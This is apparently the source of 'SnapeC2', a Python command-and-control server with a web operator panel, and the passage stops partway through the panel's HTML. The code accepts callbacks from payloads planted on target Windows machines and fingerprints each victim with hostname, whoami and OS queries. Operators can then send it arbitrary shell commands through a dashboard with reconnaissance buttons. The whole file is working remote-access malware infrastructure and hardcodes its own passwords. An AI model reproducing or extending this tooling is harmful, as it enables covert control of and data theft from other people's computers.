import socket
import threading
import json
import time
import os
import sys
import signal
import argparse
import hashlib
import hmac
import datetime
import queue
import ssl
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlparse, parse_qs
import base64

VERSION = "1.0"

# ── Color ──────────────────────────────────────────────────────
C = {
    "R": '\033[0m',   "r": '\033[91m', "g": '\033[92m',
    "y": '\033[93m',  "b": '\033[94m', "c": '\033[96m',
    "w": '\033[97m',  "d": '\033[2m',  "B": '\033[1m',
}

STAR = f"{C['y']}[{C['b']}*{C['y']}]{C['R']}"
OK   = f"{C['g']}[{C['w']}+{C['g']}]{C['R']}"
ERR  = f"{C['r']}[{C['y']}!{C['r']}]{C['R']}"
INFO = f"{C['c']}[{C['w']}i{C['c']}]{C['R']}"


_BANNER_ART = (
    "\033[91m\n"
    "   ██████╗ ███╗   ██╗  █████╗  ██████╗  ███████╗\n"
    "  ██╔════╝ ████╗  ██║ ██╔══██╗ ██╔══██╗ ██╔════╝\n"
    "  ╚█████╗  ██╔██╗ ██║ ███████║ ██████╔╝ █████╗  \n"
    "  ╚═══██╗  ██║╚██╗██║ ██╔══██║ ██╔═══╝  ██╔══╝  \n"
    "  ██████╔╝ ██║ ╚████║ ██║  ██║ ██║      ███████╗\n"
    "  ╚═════╝  ╚═╝  ╚═══╝ ╚═╝  ╚═╝ ╚═╝      ╚══════╝\033[96m\n"
    "    ██████╗██████╗      ███████╗███████╗██████╗ ██╗   ██╗███████╗██████╗\n"
    "   ██╔════╝╚════██╗     ██╔════╝██╔════╝██╔══██╗██║   ██║██╔════╝██╔══██╗\n"
    "   ██║      █████╔╝     ███████╗█████╗  ██████╔╝██║   ██║█████╗  ██████╔╝\n"
    "   ██║     ██╔═══╝      ╚════██║██╔══╝  ██╔══██╗╚██╗ ██╔╝██╔══╝  ██╔══██╗\n"
    "   ╚██████╗███████╗     ███████║███████╗██║  ██║ ╚████╔╝ ███████╗██║  ██║\n"
    "    ╚═════╝╚══════╝     ╚══════╝╚══════╝╚═╝  ╚═╝  ╚═══╝  ╚══════╝╚═╝  ╚═╝\033[0m"
)

def banner():
    ts = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    w  = 74
    print(f"\n{C['d']}{'═'*w}{C['R']}")
    print(_BANNER_ART)
    print(f"  {C['d']}{'─'*w}{C['R']}")
    print(f"  {C['d']}{'─'*w}{C['R']}")
    print(f"\n{C['d']}{'═'*w}{C['R']}\n")

class Session:
    def __init__(self, sid, sock, addr):
        self.id        = sid
        self.sock      = sock
        self.addr      = addr[0]
        self.port      = addr[1]
        self.connected = datetime.datetime.now()
        self.last_seen = datetime.datetime.now()
        self.hostname  = "unknown"
        self.username  = "unknown"
        self.os        = "unknown"
        self.alive     = True
        self.lock      = threading.Lock()
        self.cmd_queue = queue.Queue()
        self.out_queue = queue.Queue()

    def send(self, cmd: str) -> str:
        if not self.alive:
            return "[session dead]"
        try:
            with self.lock:
                self.sock.settimeout(30)
                self.sock.sendall((cmd + "\n").encode())
                output = b""
                while True:
                    try:
                        chunk = self.sock.recv(4096)
                        if not chunk:
                            break
                        output += chunk
                        if output.endswith(b"> ") or b"PS>" in output[-20:]:
                            break
                    except socket.timeout:
                        break
                return output.decode(errors="replace").strip()
        except Exception as e:
            self.alive = False
            return f"[error: {e}]"

    def info_dict(self):
        return {
            "id":        self.id,
            "ip":        self.addr,
            "port":      self.port,
            "hostname":  self.hostname,
            "username":  self.username,
            "os":        self.os,
            "connected": self.connected.strftime("%Y-%m-%d %H:%M:%S"),
            "last_seen": self.last_seen.strftime("%Y-%m-%d %H:%M:%S"),
            "alive":     self.alive,
        }


class SessionManager:
    def __init__(self):
        self._sessions = {}
        self._lock     = threading.Lock()
        self._next_id  = 1

    def add(self, sock, addr) -> Session:
        with self._lock:
            sid = self._next_id
            self._next_id += 1
            s = Session(sid, sock, addr)
            self._sessions[sid] = s
            return s

    def get(self, sid: int) -> Session:
        return self._sessions.get(sid)

    def all(self) -> list:
        return list(self._sessions.values())

    def alive(self) -> list:
        return [s for s in self._sessions.values() if s.alive]

    def remove(self, sid: int):
        with self._lock:
            self._sessions.pop(sid, None)

    def prune(self):
        with self._lock:
            dead = [sid for sid, s in self._sessions.items() if not s.alive]
            for sid in dead:
                del self._sessions[sid]


SM = SessionManager()
LOG = []


def log(msg: str, level: str = "info"):
    ts    = datetime.datetime.now().strftime("%H:%M:%S")
    entry = {"ts": ts, "level": level, "msg": msg}
    LOG.append(entry)
    if len(LOG) > 500:
        LOG.pop(0)
    icons = {"info": INFO, "ok": OK, "err": ERR, "star": STAR}
    icon  = icons.get(level, INFO)
    print(f"{icon} [{ts}] {msg}")

def do_handshake(sess: Session) -> bool:
    try:
        nonce = os.urandom(16).hex()
        ts    = str(int(time.time()))
        sess.sock.settimeout(10)
        sess.sock.sendall(f"CHALLENGE:{nonce}:{ts}\n".encode())

        resp = b""
        while not resp.endswith(b"\n"):
            chunk = sess.sock.recv(1)
            if not chunk:
                return False
            resp += chunk

        resp = resp.decode().strip()
        if not resp.startswith("RESPONSE:"):
            return False

        client_mac  = resp[9:]
        expected    = hmac.new(SHARED_KEY, (nonce + ts).encode(), "sha256").hexdigest()
        return hmac.compare_digest(client_mac, expected)
    except Exception as e:
        log(f"Handshake error: {e}", "err")
        return False


def handle_session(sess: Session):
    log(f"Connection #{sess.id} from {sess.addr}:{sess.port}", "info")

    if not NO_AUTH and not do_handshake(sess):
        log(f"#{sess.id} auth failed ({sess.addr}) — rejected", "err")
        try: sess.sock.close()
        except: pass
        SM.remove(sess.id)
        return

    log(f"New session #{sess.id} from {sess.addr}:{sess.port}", "ok")
    try:
        hostname = sess.send("hostname")
        if hostname and len(hostname) < 100:
            sess.hostname = hostname.split("\n")[-1].strip().replace("PS>", "").strip()

        whoami = sess.send("whoami")
        if whoami and len(whoami) < 100:
            sess.username = whoami.split("\n")[-1].strip().replace("PS>", "").strip()

        osinfo = sess.send("[System.Environment]::OSVersion.VersionString")
        if osinfo and len(osinfo) < 200:
            sess.os = osinfo.split("\n")[-1].strip().replace("PS>", "").strip()
    except:
        pass

    log(f"Session #{sess.id} — {sess.username}@{sess.hostname} ({sess.os})", "star")

    while sess.alive:
        time.sleep(10)
        try:
            sess.sock.settimeout(5)
            sess.sock.sendall(b"echo alive\n")
            data = sess.sock.recv(256)
            if not data:
                raise Exception("no data")
            sess.last_seen = datetime.datetime.now()
        except:
            sess.alive = False
            log(f"Session #{sess.id} died ({sess.addr})", "err")
            break


def shell_listener(host: str, port: int):
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        srv.bind((host, port))
        srv.listen(50)
        log(f"Shell listener on {host}:{port}", "ok")
    except Exception as e:
        log(f"Cannot bind shell listener on port {port}: {e}", "err")
        sys.exit(1)

    while True:
        try:
            conn, addr = srv.accept()
            sess = SM.add(conn, addr)
            t = threading.Thread(target=handle_session, args=(sess,), daemon=True)
            t.start()
        except Exception as e:
            log(f"Accept error: {e}", "err")

WEB_PASSWORD = "snapec2"
SHARED_KEY   = b"snapec2_secret"
NO_AUTH      = False
TOKENS       = set()


def make_token(password: str) -> str:
    return hashlib.sha256((password + "snapec2_salt").encode()).hexdigest()[:32]


def check_auth(handler) -> bool:
    cookie = handler.headers.get("Cookie", "")
    for part in cookie.split(";"):
        k, _, v = part.strip().partition("=")
        if k.strip() == "ps_token" and v.strip() in TOKENS:
            return True
    auth = handler.headers.get("Authorization", "")
    if auth.startswith("Bearer ") and auth[7:] in TOKENS:
        return True
    return False


HTML_PAGE = r"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>SnapeC2</title>
<style>
  @import url('https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@300;400;500;700&family=Orbitron:wght@400;700;900&display=swap');

  :root {
    --bg:       #04070a;
    --bg2:      #080d12;
    --surface:  #0b1118;
    --surface2: #0f1822;
    --border:   #16222e;
    --border2:  #1e3048;
    --accent:   #e63946;
    --accent2:  #00d4ff;
    --accent3:  #7c3aed;
    --green:    #00ff88;
    --yellow:   #ffd60a;
    --orange:   #ff6b35;
    --text:     #cdd6e0;
    --text2:    #8899aa;
    --dim:      #3d5066;
  }

  * { margin:0; padding:0; box-sizing:border-box; }

  body {
    background: var(--bg);
    color: var(--text);
    font-family: 'JetBrains Mono', monospace;
    min-height: 100vh;
    overflow: hidden;
  }

  /* CRT scanlines */
  body::after {
    content: '';
    position: fixed; inset: 0;
    background: repeating-linear-gradient(
      0deg, transparent, transparent 3px,
      rgba(0,0,0,0.04) 3px, rgba(0,0,0,0.04) 4px
    );
    pointer-events: none;
    z-index: 9998;
  }

  /* Corner glow accents */
  body::before {
    content: '';
    position: fixed;
    top: -200px; left: -200px;
    width: 500px; height: 500px;
    background: radial-gradient(circle, rgba(230,57,70,0.04) 0%, transparent 70%);
    pointer-events: none;
    z-index: 0;
  }

  /* ── HEADER ─────────────────────────────────────────────── */
  header {
    position: relative;
    border-bottom: 1px solid var(--border2);
    padding: 0 28px;
    height: 52px;
    display: flex;
    align-items: center;
    justify-content: space-between;
    background: linear-gradient(180deg, #0d1825 0%, var(--surface) 100%);
    z-index: 100;
  }

  header::after {
    content: '';
    position: absolute;
    bottom: -1px; left: 0; right: 0;
    height: 1px;
    background: linear-gradient(90deg, transparent, var(--accent2), var(--accent3), var(--accent), transparent);
    opacity: 0.4;
  }

  .logo {
    display: flex;
    align-items: center;
    gap: 10px;
    font-family: 'Orbitron', monospace;
    font-size: 17px;
    font-weight: 900;
    letter-spacing: 4px;
  }

  .logo-icon {
    width: 28px; height: 28px;
    border: 1px solid var(--accent);
    border-radius: 4px;
    display: flex; align-items: center; justify-content: center;
    font-size: 14px;
    box-shadow: 0 0 10px rgba(230,57,70,0.3), inset 0 0 8px rgba(230,57,70,0.1);
  }

  .logo-text { color: var(--accent); text-shadow: 0 0 20px rgba(230,57,70,0.4); }
  .logo-text span { color: var(--accent2); text-shadow: 0 0 20px rgba(0,212,255,0.4); }

  .logo-ver {
    font-size: 9px;
    color: var(--dim);
    font-weight: 400;
    letter-spacing: 1px;
    border: 1px solid var(--border2);
    padding: 2px 6px;
    border-radius: 2px;
    margin-left: 4px;
  }

  .hdr-right {
    display: flex;
    align-items: center;
    gap: 20px;
    font-size: 10px;
  }

  .hdr-pill {
    display: flex;
    align-items: center;
    gap: 6px;
    background: var(--bg2);
    border: 1px solid var(--border);
    padding: 4px 10px;
    border-radius: 20px;
    color: var(--text2);
    letter-spacing: 1px;
  }

  .hdr-pill .dot {
    width: 5px; height: 5px;
    border-radius: 50%;
    background: var(--green);
    box-shadow: 0 0 5px var(--green);
    animation: blink 2s ease-in-out infinite;
  }

  @keyframes blink {
    0%,100% { opacity:1; box-shadow: 0 0 5px var(--green); }
    50%      { opacity:.3; box-shadow: none; }
  }

  .hdr-pill.sessions { border-color: rgba(0,212,255,0.25); }
  .hdr-pill.sessions .n { color: var(--accent2); font-weight: 700; font-size: 12px; }

  .hdr-time {
    font-family: 'Orbitron', monospace;
    font-size: 12px;
    color: var(--dim);
    letter-spacing: 2px;
    min-width: 80px;
    text-align: right;
  }

  /* ── LAYOUT ─────────────────────────────────────────────── */
  .layout {
    display: grid;
    grid-template-columns: 260px 1fr;
    height: calc(100vh - 52px);
    overflow: hidden;
  }

  /* ── SIDEBAR ────────────────────────────────────────────── */
  .sidebar {
    background: var(--surface);
    border-right: 1px solid var(--border2);
    display: flex;
    flex-direction: column;
    overflow: hidden;
  }

  .sidebar-hdr {
    padding: 12px 14px;
    border-bottom: 1px solid var(--border);
    display: flex;
    align-items: center;
    justify-content: space-between;
  }

  .sidebar-title {
    font-size: 9px;
    letter-spacing: 3px;
    text-transform: uppercase;
    color: var(--dim);
  }

  .badge {
    background: var(--accent);
    color: white;
    font-size: 9px;
    font-weight: 700;
    border-radius: 8px;
    padding: 2px 7px;
    letter-spacing: 0;
    min-width: 20px;
    text-align: center;
  }

  .badge.zero { background: var(--border2); color: var(--dim); }

  .sessions-list {
    flex: 1;
    overflow-y: auto;
    padding: 10px;
    display: flex;
    flex-direction: column;
    gap: 6px;
  }

  .sessions-list::-webkit-scrollbar { width: 3px; }
  .sessions-list::-webkit-scrollbar-track { background: transparent; }
  .sessions-list::-webkit-scrollbar-thumb { background: var(--border2); border-radius: 2px; }

  .empty-state {
    flex: 1;
    display: flex;
    flex-direction: column;
    align-items: center;
    justify-content: center;
    gap: 8px;
    color: var(--dim);
    padding: 32px 16px;
    text-align: center;
  }

  .empty-icon { font-size: 28px; opacity: 0.15; }
  .empty-text { font-size: 10px; letter-spacing: 1px; line-height: 2; }

  .session-card {
    padding: 11px 12px;
    border: 1px solid var(--border);
    border-radius: 6px;
    cursor: pointer;
    transition: all 0.12s;
    background: var(--bg2);
    position: relative;
    overflow: hidden;
  }

  .session-card::before {
    content: '';
    position: absolute;
    left: 0; top: 0; bottom: 0;
    width: 2px;
    background: var(--dim);
    transition: background 0.12s;
  }

  .session-card:hover { border-color: var(--border2); background: var(--surface2); }
  .session-card:hover::before, .session-card.active::before { background: var(--accent2); }

  .session-card.active {
    border-color: rgba(0,212,255,0.3);
    background: rgba(0,212,255,0.04);
    box-shadow: 0 0 0 1px rgba(0,212,255,0.1);
  }

  .session-card.dead { opacity: 0.35; }
  .session-card.dead::before { background: var(--accent); }

  .sc-top {
    display: flex;
    align-items: center;
    justify-content: space-between;
    margin-bottom: 5px;
  }

  .sc-id {
    font-size: 9px;
    letter-spacing: 2px;
    color: var(--accent2);
    font-family: 'Orbitron', monospace;
  }

  .sc-status {
    display: flex;
    align-items: center;
    gap: 4px;
    font-size: 9px;
    color: var(--dim);
    letter-spacing: 1px;
  }

  .sc-dot {
    width: 4px; height: 4px;
    border-radius: 50%;
  }
  .sc-dot.alive { background: var(--green); box-shadow: 0 0 4px var(--green); animation: blink 2s infinite; }
  .sc-dot.dead  { background: var(--accent); }

  .sc-host {
    font-size: 11px;
    color: var(--text);
    margin-bottom: 3px;
    white-space: nowrap;
    overflow: hidden;
    text-overflow: ellipsis;
  }

  .sc-meta { font-size: 10px; color: var(--dim); }

  /* ── MAIN ───────────────────────────────────────────────── */
  .main {
    display: flex;
    flex-direction: column;
    overflow: hidden;
    background: var(--bg);
  }

  /* Stats */
  .stats {
    display: grid;
    grid-template-columns: repeat(4, 1fr);
    border-bottom: 1px solid var(--border);
    background: var(--surface);
    flex-shrink: 0;
  }

  .stat {
    padding: 14px 20px;
    border-right: 1px solid var(--border);
    position: relative;
    overflow: hidden;
  }

  .stat:last-child { border-right: none; }

  .stat::before {
    content: '';
    position: absolute;
    top: 0; left: 0; right: 0;
    height: 1px;
  }

  .stat.s-cyan::before   { background: linear-gradient(90deg, transparent, var(--accent2), transparent); opacity: 0.5; }
  .stat.s-green::before  { background: linear-gradient(90deg, transparent, var(--green), transparent); opacity: 0.5; }
  .stat.s-red::before    { background: linear-gradient(90deg, transparent, var(--accent), transparent); opacity: 0.5; }
  .stat.s-yellow::before { background: linear-gradient(90deg, transparent, var(--yellow), transparent); opacity: 0.5; }

  .stat-lbl {
    font-size: 8px;
    letter-spacing: 2.5px;
    text-transform: uppercase;
    color: var(--dim);
    margin-bottom: 6px;
  }

  .stat-val {
    font-family: 'Orbitron', monospace;
    font-size: 26px;
    font-weight: 700;
    line-height: 1;
  }

  .stat.s-cyan   .stat-val { color: var(--accent2); text-shadow: 0 0 20px rgba(0,212,255,0.35); }
  .stat.s-green  .stat-val { color: var(--green);   text-shadow: 0 0 20px rgba(0,255,136,0.35); }
  .stat.s-red    .stat-val { color: var(--accent);  text-shadow: 0 0 20px rgba(230,57,70,0.35); }
  .stat.s-yellow .stat-val { color: var(--yellow);  text-shadow: 0 0 20px rgba(255,214,10,0.35); }

  /* Terminal area */
  .term-wrap {
    flex: 1;
    display: flex;
    flex-direction: column;
    overflow: hidden;
    padding: 14px;
    gap: 10px;
  }

  .no-sess {
    flex: 1;
    display: flex;
    flex-direction: column;
    align-items: center;
    justify-content: center;
    gap: 16px;
    color: var(--dim);
  }

  .no-sess-ghost { font-size: 52px; opacity: 0.08; filter: grayscale(1); }
  .no-sess-txt { font-size: 11px; letter-spacing: 2px; color: var(--dim); }
  .no-sess-sub { font-size: 10px; color: var(--border2); }

  .info-bar {
    display: flex;
    gap: 0;
    background: var(--surface2);
    border: 1px solid var(--border);
    border-radius: 6px;
    overflow: hidden;
    flex-shrink: 0;
  }

  .ib-item {
    padding: 7px 14px;
    border-right: 1px solid var(--border);
    font-size: 10px;
    color: var(--dim);
    letter-spacing: 1px;
    white-space: nowrap;
  }

  .ib-item:last-child { border-right: none; }
  .ib-item .v { color: var(--text); margin-left: 4px; }

  .quick-bar {
    display: flex;
    gap: 5px;
    flex-wrap: wrap;
    flex-shrink: 0;
  }

  .qb {
    background: var(--surface);
    border: 1px solid var(--border);
    color: var(--dim);
    font-family: 'JetBrains Mono', monospace;
    font-size: 9px;
    padding: 4px 9px;
    border-radius: 4px;
    cursor: pointer;
    transition: all 0.1s;
    letter-spacing: 0.5px;
  }

  .qb:hover {
    border-color: var(--accent2);
    color: var(--accent2);
    background: rgba(0,212,255,0.06);
  }

  .output {
    flex: 1;
    background: #020508;
    border: 1px solid var(--border);
    border-radius: 6px;
    padding: 14px 16px;
    overflow-y: auto;
    font-size: 11.5px;
    line-height: 1.65;
    white-space: pre-wrap;
    word-break: break-all;
    position: relative;
  }

  .output::before {
    content: 'OUTPUT';
    position: absolute;
    top: 10px; right: 14px;
    font-size: 8px;
    letter-spacing: 2px;
    color: var(--border2);
  }

  .output::-webkit-scrollbar { width: 3px; }
  .output::-webkit-scrollbar-thumb { background: var(--border2); border-radius: 2px; }

  .output .cmd-echo { color: var(--accent2); }
  .output .out      { color: #9fdc8a; }
  .output .err-out  { color: var(--accent); }
  .output .sys      { color: var(--dim); font-style: italic; font-size: 10.5px; }
  .output .ts       { color: var(--border2); }

  .inp-row {
    display: flex;
    gap: 8px;
    align-items: stretch;
    flex-shrink: 0;
  }

  .inp-prompt {
    background: var(--surface2);
    border: 1px solid var(--border);
    border-right: none;
    border-radius: 6px 0 0 6px;
    padding: 0 12px;
    display: flex;
    align-items: center;
    font-family: 'Orbitron', monospace;
    font-size: 10px;
    color: var(--accent);
    letter-spacing: 1px;
    white-space: nowrap;
  }

  .cmd-in {
    flex: 1;
    background: var(--surface2);
    border: 1px solid var(--border);
    border-left: none;
    border-right: none;
    color: var(--text);
    font-family: 'JetBrains Mono', monospace;
    font-size: 12px;
    padding: 10px 14px;
    outline: none;
    transition: border-color 0.12s;
  }

  .cmd-in:focus { border-color: rgba(0,212,255,0.5); }
  .cmd-in::placeholder { color: var(--dim); font-size: 11px; }

  .exec-btn {
    background: linear-gradient(135deg, var(--accent) 0%, #c0392b 100%);
    color: white;
    border: 1px solid var(--accent);
    border-left: none;
    border-radius: 0 6px 6px 0;
    font-family: 'Orbitron', monospace;
    font-size: 10px;
    font-weight: 700;
    letter-spacing: 2px;
    padding: 0 20px;
    cursor: pointer;
    transition: all 0.12s;
    text-transform: uppercase;
    white-space: nowrap;
  }

  .exec-btn:hover { filter: brightness(1.2); box-shadow: 0 0 18px rgba(230,57,70,0.4); }
  .exec-btn:disabled { opacity: 0.35; cursor: not-allowed; filter: none; }

  /* Event log */
  .evlog {
    flex-shrink: 0;
    height: 110px;
    border-top: 1px solid var(--border);
    background: var(--surface);
    overflow-y: auto;
    padding: 6px 14px;
    display: flex;
    flex-direction: column;
    gap: 1px;
  }

  .evlog::-webkit-scrollbar { width: 3px; }
  .evlog::-webkit-scrollbar-thumb { background: var(--border2); }

  .ev {
    display: grid;
    grid-template-columns: 56px 50px 1fr;
    gap: 8px;
    font-size: 10px;
    padding: 2px 0;
    border-bottom: 1px solid rgba(22,34,46,0.5);
    align-items: baseline;
  }

  .ev-ts  { color: var(--border2); font-family: 'Orbitron', monospace; font-size: 9px; }
  .ev-lvl { font-size: 8px; letter-spacing: 1px; padding: 1px 5px; border-radius: 2px; text-align: center; }

  .ev.ok   .ev-lvl { color: var(--green);   background: rgba(0,255,136,0.08); border: 1px solid rgba(0,255,136,0.15); }
  .ev.err  .ev-lvl { color: var(--accent);  background: rgba(230,57,70,0.08); border: 1px solid rgba(230,57,70,0.15); }
  .ev.star .ev-lvl { color: var(--accent2); background: rgba(0,212,255,0.08); border: 1px solid rgba(0,212,255,0.15); }
  .ev.info .ev-lvl { color: var(--dim);     background: rgba(61,80,102,0.2);  border: 1px solid var(--border); }

  .ev.ok   .ev-msg { color: var(--green); }
  .ev.err  .ev-msg { color: var(--accent); }
  .ev.star .ev-msg { color: var(--accent2); }
  .ev.info .ev-msg { color: var(--text2); }

  /* ── LOGIN ──────────────────────────────────────────────── */
  #login-overlay {
    position: fixed; inset: 0;
    background: rgba(4,7,10,0.96);
    display: flex;
    align-items: center;
    justify-content: center;
    z-index: 10000;
    backdrop-filter: blur(4px);
  }

  .login-wrap {
    background: var(--surface);
    border: 1px solid var(--border2);
    border-radius: 10px;
    padding: 44px;
    width: 380px;
    text-align: center;
    position: relative;
    box-shadow: 0 0 80px rgba(0,0,0,0.8), 0 0 40px rgba(230,57,70,0.06);
  }

  .login-wrap::before {
    content: '';
    position: absolute;
    top: 0; left: 20%; right: 20%;
    height: 1px;
    background: linear-gradient(90deg, transparent, var(--accent), transparent);
    opacity: 0.6;
  }

  .login-logo {
    font-family: 'Orbitron', monospace;
    font-size: 26px;
    font-weight: 900;
    color: var(--accent);
    text-shadow: 0 0 30px rgba(230,57,70,0.5);
    letter-spacing: 5px;
    margin-bottom: 4px;
  }

  .login-logo span { color: var(--accent2); text-shadow: 0 0 30px rgba(0,212,255,0.5); }

  .login-badge {
    display: inline-block;
    font-size: 8px;
    letter-spacing: 3px;
    color: var(--dim);
    border: 1px solid var(--border2);
    padding: 3px 10px;
    border-radius: 10px;
    margin-bottom: 32px;
  }

  .login-in {
    width: 100%;
    background: var(--bg2);
    border: 1px solid var(--border2);
    color: var(--text);
    font-family: 'JetBrains Mono', monospace;
    font-size: 14px;
    padding: 13px 16px;
    border-radius: 6px;
    outline: none;
    margin-bottom: 12px;
    text-align: center;
    letter-spacing: 4px;
    transition: border-color 0.15s, box-shadow 0.15s;
  }

  .login-in:focus {
    border-color: var(--accent);
    box-shadow: 0 0 0 2px rgba(230,57,70,0.15);
  }

  .login-btn {
    width: 100%;
    background: linear-gradient(135deg, var(--accent) 0%, #c0392b 100%);
    color: white;
    border: none;
    font-family: 'Orbitron', monospace;
    font-size: 11px;
    font-weight: 700;
    letter-spacing: 3px;
    padding: 13px;
    border-radius: 6px;
    cursor: pointer;
    transition: all 0.15s;
    text-transform: uppercase;
  }

  .login-btn:hover {
    filter: brightness(1.15);
    box-shadow: 0 0 30px rgba(230,57,70,0.4);
  }

  .login-err {
    color: var(--accent);
    font-size: 10px;
    margin-top: 12px;
    letter-spacing: 1px;
    min-height: 16px;
  }
</style>
</head>
<body>

<!-- Login -->
<div id="login-overlay">
  <div class="login-wrap">
    <div class="login-logo">SEVERUS SNAPE</div>
    <div class="login-badge">C2 SERVER — RESTRICTED ACCESS</div>
    <input type="password" class="login-in" id="pw-input" placeholder="· · · · · · · ·" autocomplete="off" />
    <button class="login-btn" onclick="doLogin()">AUTHENTICATE</button>
    <div class="login-err" id="login-err"></div>
  </div>
</div>

<!-- Header -->
<header>
  <div class="logo">
    <div class="logo-text">SEVERUS SNAPE</div>
    <div class="logo-ver">C2</div>
  </div>
  <div class="hdr-right">
    <div class="hdr-pill">
      <span class="dot"></span>
      ONLINE
    </div>
    <div class="hdr-pill sessions">
      <span class="n" id="hdr-sess">0</span>&nbsp;SESSION
    </div>
    <div class="hdr-time" id="hdr-time">00:00:00</div>
  </div>
</header>

<!-- Layout -->
<div class="layout">

  <!-- Sidebar -->
  <div class="sidebar">
    <div class="sidebar-hdr">
      <span class="sidebar-title">Sessions</span>
      <span class="badge zero" id="sess-badge">0</span>
    </div>
    <div class="sessions-list" id="sessions-list">
      <div class="empty-state">
        <div class="empty-text">Waiting for connections...<br>Deploy a SnapeC2 payload<br>on the target machine.</div>
      </div>
    </div>
  </div>

  <!-- Main -->
  <div class="main">
    <!-- Stats -->
    <div class="stats">
      <div class="stat s-cyan">
        <div class="stat-lbl">Total</div>
        <div class="stat-val" id="s-total">0</div>
      </div>
      <div class="stat s-green">
        <div class="stat-lbl">Active</div>
        <div class="stat-val" id="s-alive">0</div>
      </div>
      <div class="stat s-red">
        <div class="stat-lbl">Dead</div>
        <div class="stat-val" id="s-dead">0</div>
      </div>
      <div class="stat s-yellow">
        <div class="stat-lbl">Commands</div>
        <div class="stat-val" id="s-cmds">0</div>
      </div>
    </div>

    <!-- Terminal -->
    <div class="term-wrap" id="term-wrap">
      <div class="no-sess">
        <div class="no-sess-txt">NO SESSION SELECTED</div>
        <div class="no-sess-sub">click a session in the sidebar to begin</div>
      </div>
    </div>

    <!-- Event log -->
    <div class="evlog" id="evlog">
      <div class="ev info">
        <span class="ev-ts">--:--:--</span>
        <span class="ev-lvl">INFO</span>
        <span class="ev-msg">SnapeC2 initialized</span>
      </div>
    </div>
  </div>
</div>

<script>
let token = localStorage.getItem('ps_token') || '';
let activeSid = null;
let cmdCount = 0;
let cmdHistory = [];
let histIdx = -1;

async function doLogin() {
  const pw  = document.getElementById('pw-input').value;
  const res = await fetch('/api/login', {
    method: 'POST',
    headers: {'Content-Type':'application/json'},
    body: JSON.stringify({password: pw})
  });
  const data = await res.json();
  if (data.ok) {
    token = data.token;
    localStorage.setItem('ps_token', token);
    document.cookie = `ps_token=${token}; path=/`;
    document.getElementById('login-overlay').style.display = 'none';
    startPolling();
  } else {
    const el = document.getElementById('login-err');
    el.textContent = '✗ Invalid credentials';
    document.getElementById('pw-input').style.borderColor = 'var(--accent)';
    setTimeout(() => { el.textContent = ''; document.getElementById('pw-input').style.borderColor = ''; }, 2500);
  }
}

window.addEventListener('load', async () => {
  if (token) {
    const res = await fetch('/api/sessions', { headers: {'Authorization': `Bearer ${token}`} });
    if (res.ok) {
      document.getElementById('login-overlay').style.display = 'none';
      startPolling();
    } else { token = ''; localStorage.removeItem('ps_token'); }
  }
  document.getElementById('pw-input').addEventListener('keydown', e => { if (e.key === 'Enter') doLogin(); });
});

async function api(path, method='GET', body=null) {
  const opts = { method, headers: {'Authorization': `Bearer ${token}`, 'Content-Type': 'application/json'} };
  if (body) opts.body = JSON.stringify(body);
  try {
    const res = await fetch(path, opts);
    if (!res.ok) return null;
    return res.json();
  } catch { return null; }
}

setInterval(() => {
  document.getElementById('hdr-time').textContent = new Date().toTimeString().slice(0,8);
}, 1000);

function startPolling() {
  refreshSessions();
  refreshLogs();
  setInterval(refreshSessions, 3000);
  setInterval(refreshLogs, 4000);
}

async function refreshSessions() {
  const data = await api('/api/sessions');
  if (!data) return;
  const sessions = data.sessions;
  const alive    = sessions.filter(s => s.alive).length;
  const dead     = sessions.length - alive;

  const badge = document.getElementById('sess-badge');
  badge.textContent = alive;
  badge.className   = 'badge' + (alive === 0 ? ' zero' : '');
  document.getElementById('hdr-sess').textContent  = alive;
  document.getElementById('s-total').textContent   = sessions.length;
  document.getElementById('s-alive').textContent   = alive;
  document.getElementById('s-dead').textContent    = dead;
  document.getElementById('s-cmds').textContent    = cmdCount;

  const list = document.getElementById('sessions-list');
  if (sessions.length === 0) {
    list.innerHTML = `<div class="empty-state">
      <div class="empty-text">Waiting for connections...<br>Deploy a SnapeC2 payload<br>on the target machine.</div>
    </div>`;
    return;
  }

  list.innerHTML = sessions.map(s => `
    <div class="session-card ${!s.alive ? 'dead' : ''} ${s.id === activeSid ? 'active' : ''}"
         onclick="selectSession(${s.id})">
      <div class="sc-top">
        <span class="sc-id">SESSION #${String(s.id).padStart(3,'0')}</span>
        <span class="sc-status">
          <span class="sc-dot ${s.alive ? 'alive' : 'dead'}"></span>
          ${s.alive ? 'ALIVE' : 'DEAD'}
        </span>
      </div>
      <div class="sc-host">${s.username}@${s.hostname}</div>
      <div class="sc-meta">${s.ip} · ${s.connected.slice(11,19)}</div>
    </div>
  `).join('');
}

async function refreshLogs() {
  const data = await api('/api/logs');
  if (!data) return;
  const lvlLabel = { ok: 'OK', err: 'ERR', star: 'NEW', info: 'INFO' };
  document.getElementById('evlog').innerHTML = data.logs.slice(-40).reverse().map(e => `
    <div class="ev ${e.level}">
      <span class="ev-ts">${e.ts}</span>
      <span class="ev-lvl">${lvlLabel[e.level] || 'INFO'}</span>
      <span class="ev-msg">${escHtml(e.msg)}</span>
    </div>
  `).join('');
}

// ── Session select ───────────────────────────────────────────
function selectSession(sid) {
  activeSid = sid;
  refreshSessions();
  renderTerminal(sid);
}

async function renderTerminal(sid) {
  const data = await api('/api/sessions');
  if (!data) return;
  const sess = data.sessions.find(s => s.id === sid);
  if (!sess) return;

  const alive = sess.alive;
  document.getElementById('term-wrap').innerHTML = `
    <div class="info-bar">
      <div class="ib-item">HOST<span class="v">${sess.hostname}</span></div>
      <div class="ib-item">USER<span class="v">${sess.username}</span></div>
      <div class="ib-item">IP<span class="v">${sess.ip}</span></div>
      <div class="ib-item">OS<span class="v">${(sess.os || 'Windows').split(' ').slice(0,2).join(' ')}</span></div>
      <div class="ib-item">STATUS<span class="v" style="color:${alive ? 'var(--green)' : 'var(--accent)'}">${alive ? '● ALIVE' : '○ DEAD'}</span></div>
    </div>
    <div class="quick-bar">
      <button class="qb" onclick="quickCmd('whoami')">whoami</button>
      <button class="qb" onclick="quickCmd('hostname')">hostname</button>
      <button class="qb" onclick="quickCmd('ipconfig /all')">ipconfig</button>
      <button class="qb" onclick="quickCmd('systeminfo')">sysinfo</button>
